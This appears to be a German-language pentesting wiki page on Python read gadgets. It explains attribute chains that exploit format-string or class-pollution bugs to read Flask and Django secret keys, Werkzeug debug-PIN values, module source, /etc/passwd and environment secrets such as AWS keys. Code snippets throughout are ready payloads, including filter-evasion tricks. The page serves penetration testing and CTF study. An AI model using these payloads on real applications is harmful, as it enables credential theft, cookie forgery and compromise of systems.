# <span class="translation-source-anchor" id="python-internal-read-gadgets"></span>Interne Python-Lese-Gadgets

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Grundlegende Informationen

Verschiedene Schwachstellen wie [**Python-Formatstrings**](bypass-python-sandboxes/index.html#python-format-string) oder [**Class Pollution**](class-pollution-pythons-prototype-pollution.md) können es ermöglichen, **interne Python-Daten zu lesen, aber keinen Code auszuführen**. Ein Penetrationstester muss diese Leseberechtigungen daher optimal nutzen, um **sensible Informationen zu erhalten und die Schwachstelle auszunutzen**.

### <span class="translation-source-anchor" id="flask---read-secret-key"></span>Flask – Secret Key auslesen

Die Hauptseite einer Flask-Anwendung enthält wahrscheinlich das globale Objekt **`app`** , in dem dieser **Secret Key konfiguriert ist**.

```python
app = Flask(__name__, template_folder='templates')
app.secret_key = '(:secret:)'
```

In diesem Fall lässt sich auf dieses Objekt mit einem beliebigen Gadget zugreifen, das **den Zugriff auf globale Objekte ermöglicht** , wie auf der Seite [**Python-Sandboxen umgehen**](bypass-python-sandboxes/index.html) beschrieben.

Wenn sich **die Schwachstelle in einer anderen Python-Datei befindet**, benötigst du ein Gadget, mit dem du Dateien durchlaufen und so zur Hauptdatei gelangen kannst, um auf das **globale Objekt `app.secret_key`** zuzugreifen und mithilfe dieses Schlüssels [**deine Berechtigungen zu erweitern** ](../../network-services-pentesting/pentesting-web/flask.md#flask-unsign).

Eine Payload wie diese [aus diesem Write-up](https://ctftime.org/writeup/36082):<sup>[[3]](#references)</sup>

```python
__init__.__globals__.__loader__.__init__.__globals__.sys.modules.__main__.app.secret_key
```

Verwende diese Payload, um **`app.secret_key` auszulesen**. Ermöglicht dir der ursprüngliche Fehler auch Schreibzugriffe (zum Beispiel durch Class Pollution), kannst du denselben Pfad verwenden, um den Schlüssel zu ersetzen und Flask-Cookies mit höheren Berechtigungen zu signieren.

### <span class="translation-source-anchor" id="werkzeug---machine_id-and-node-uuid"></span>Werkzeug – machine_id und Node-UUID

[**Mit diesen Payloads aus diesem Write-up**](https://vozec.fr/writeups/tweedle-dum-dee/) kannst du auf die **machine_id** und die **Node-UUID** zugreifen, die zu den **privaten Werten** gehören, die du benötigst, um die [**Werkzeug-PIN zu generieren**](../../network-services-pentesting/pentesting-web/werkzeug.md) und bei **aktiviertem Debug-Modus** auf die Python-Konsole unter `/console` zuzugreifen:<sup>[[4]](#references)</sup>

```python
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug]._machine_id}
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug].uuid._node}
```

> [!WARNING]
> Beachte, dass du den **lokalen Pfad des Servers zur `app.py`** herausfinden kannst, indem du auf der Webseite einen **Fehler** verursachst, der dir den **Pfad anzeigt**.

Wenn sich die Schwachstelle in einer anderen Python-Datei befindet, sieh dir den vorherigen Flask-Trick an, um auf die Objekte in der Haupt-Python-Datei zuzugreifen.

### <span class="translation-source-anchor" id="django---secret_key-and-settings-module"></span>Django – SECRET_KEY und Einstellungsmodul

Das Django-Einstellungsobjekt wird beim Start der Anwendung in `sys.modules` zwischengespeichert. Mit ausschließlich lesenden Zugriffsmöglichkeiten kannst du den **`SECRET_KEY`**, Ersatzschlüssel, Datenbank-Zugangsdaten oder Signatursalze auslesen:

```python
# When DJANGO_SETTINGS_MODULE is set (usual case)
sys.modules[os.environ['DJANGO_SETTINGS_MODULE']].SECRET_KEY

# Through the global settings proxy
a = sys.modules['django.conf'].settings
(a.SECRET_KEY, a.SECRET_KEY_FALLBACKS, a.DATABASES, a.SIGNING_BACKEND,
 a.SESSION_ENGINE, a.SESSION_SERIALIZER)
```

Befindet sich das verwundbare Gadget in einem anderen Modul, durchsuche zuerst die globalen Variablen:

```python
__init__.__globals__['sys'].modules['django.conf'].settings.SECRET_KEY
```

`SECRET_KEY_FALLBACKS` sind genauso wertvoll wie der aktuelle `SECRET_KEY`: Sie validieren während einer Schlüsselrotation weiterhin alte signierte Werte.<sup>[[1]](#references)</sup> Lies außerdem `SESSION_ENGINE` und `SESSION_SERIALIZER` aus, um schnell festzustellen, ob sich die Auswirkungen auf das Fälschen von Cookies beschränken oder schwerwiegender sind. Details zu den Auswirkungen auf die Webanwendung findest du auf der Seite [**Django-Penetrationstests**](../../network-services-pentesting/pentesting-web/django.md).

### <span class="translation-source-anchor" id="module-loader-gadgets---read-source-code-and-files"></span>Gadgets des Modulladers – Quellcode und Dateien auslesen

Geladene Python-Module enthalten üblicherweise ein `__loader__`. Datei-basierte Loader stellen häufig `get_source()` und `get_data()` bereit. Das sind ideale **Nur-Lese-Zugriffsmöglichkeiten** , wenn du bereits auf ein Modulobjekt zugreifen kannst, aber nicht auf `open()`:

```python
m = __init__.__globals__['sys'].modules['__main__']
m.__loader__.get_source(m.__name__)   # source of app.py / __main__
m.__loader__.get_data(m.__file__)     # raw bytes of the same file
```

Dies ist sehr nützlich, um **Konfigurationsmodule, Blueprints, Hilfsdateien oder versteckte Routen** auszulesen und API-Schlüssel, DSNs, Flag-Pfade oder zusätzliche Gadget-Einstiegspunkte zu ermitteln.

Wenn Ihnen nur die Aufzählung von Unterklassen zur Verfügung steht, durchsuchen Sie den Loader nach Namen, statt einen Index fest zu codieren:

```python
# unbound call: first argument acts as a dummy self
[c for c in object.__subclasses__() if c.__name__ == 'FileLoader'][0].get_data('.', '/etc/passwd')
```

### <span class="translation-source-anchor" id="generator--coroutine-frame-globals"></span>Globals von Generator- und Coroutine-Frames

Wenn Sie ein Generator-/Coroutine-Objekt erstellen oder darauf zugreifen können, kann dessen Frame Globals preisgeben, **ohne dass ein `__globals__`-Gadget einer Funktion benötigt wird**. Das ist nützlich gegen Filter, die nur Dunder-Namen blockieren und Frame-Attribute wie `gi_frame`, `ag_frame`, `cr_frame` oder `f_globals` übersehen:

```python
(_ for _ in ()).gi_frame.f_globals['__builtins__']
(_ for _ in ()).gi_frame.f_globals['sys'].modules['os'].environ
```

Sobald Sie die Frame-Globals haben, fahren Sie genau wie bei den anderen Gadgets fort (`sys.modules`, Einstellungsobjekte, `os.environ` usw.). Bei neueren Sandbox-Escapes wird dieser Weg immer wieder neu entdeckt, weil `gi_frame` und `f_globals` keine Dunder-Attribute sind und naive Deny-Listen sie häufig durchlassen.

### <span class="translation-source-anchor" id="environment-variables--cloud-creds-via-loaded-modules"></span>Umgebungsvariablen / Cloud-Zugangsdaten über geladene Module

In vielen Jails werden irgendwo weiterhin `os` oder `sys` importiert. Sie können jede erreichbare Funktion `__init__.__globals__` missbrauchen, um zum bereits importierten Modul `os` zu gelangen und **Umgebungsvariablen** mit API-Tokens, Cloud-Schlüsseln oder Flags auszulesen:

```python
# Classic os._wrap_close subclass index may change per version
cls = [c for c in object.__subclasses__() if 'os._wrap_close' in str(c)][0]
cls.__init__.__globals__['os'].environ['AWS_SECRET_ACCESS_KEY']
```

Wenn der Unterklassenindex gefiltert wird, verwenden Sie Loader:

```python
__loader__.__init__.__globals__['sys'].modules['os'].environ['FLAG']
```

Umgebungsvariablen enthalten häufig die einzigen Geheimnisse, die nötig sind, um vom Lesezugriff zur vollständigen Kompromittierung zu gelangen (Cloud-IAM-Schlüssel, Datenbank-URLs, Signaturschlüssel usw.).

### <span class="translation-source-anchor" id="django-unicorn-class-pollution-cve-2025-24370"></span>Django-Unicorn-Klassenverschmutzung (CVE-2025-24370)

`django-unicorn` ([**GHSA-g9wf-5777-gq43**](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43), betroffene Versionen `<0.61.0`) ermöglichte **Klassenverschmutzung** durch präparierte Komponenten-Requests. Ein Eigenschaftspfad wie `__init__.__globals__` konnte auf die Globals des Komponentenmoduls und importierte Module zugreifen; der Sicherheitshinweis zeigt, wie Django-`SECRET_KEY` und Werte in `os.environ` überschrieben werden, statt einen Nur-Lese-Exploit darzustellen.<sup>[[5]](#references)</sup> Wenn eine separate Schwachstelle Lesezugriff auf denselben Objektgraphen ermöglicht, können diese Globals Konfigurationen und Zugangsdaten offenlegen, ohne dass Codeausführung erforderlich ist.

### <span class="translation-source-anchor" id="gadget-collections-for-chaining"></span>Gadget-Sammlungen zum Verketten

Aktuelle CTFs und die Pyjail-Forschung zeigen zuverlässige Ausleseketten, die ausschließlich Attributzugriffe und die Aufzählung von Unterklassen verwenden. Von der Community gepflegte Listen wie [**pyjailbreaker**](https://github.com/jailctf/pyjailbreaker) katalogisieren Hunderte minimale Gadgets, die sich kombinieren lassen, um von Objekten zu `__globals__` zu gelangen, `sys.modules` und schließlich zu sensiblen Daten.<sup>[[2]](#references)</sup> Bevorzugen Sie **attribut- und namensbasierte Suchen** gegenüber rohen Unterklassenindizes, da sich die Position von `os._wrap_close`, `FileLoader`, `warnings.catch_warnings`, usw. zwischen Python-Versionen und je nach zusätzlich importierten Bibliotheken ändert.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Dokumentation zur kryptografischen Signierung in Django](https://docs.djangoproject.com/en/6.0/topics/signing/)
- [2] [pyjailbreaker – Wiki zu Python-Sandbox-Gadgets](https://github.com/jailctf/pyjailbreaker)
- [3] [CTFtime.org / idekCTF 2022 / task manager / Write-up](https://ctftime.org/writeup/36082)
- [4] [Tweedle Dum & Dee – Write-up zu FCSC 2023](https://vozec.fr/writeups/tweedle-dum-dee/)
- [5] [Schwachstelle durch Django-Unicorn-Klassenverschmutzung mit möglichen Folgen wie RCE, XSS, DoS und Authentifizierungsumgehung (GHSA-g9wf-5777-gq43)](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43)

{{#include ../../banners/hacktricks-training.md}}
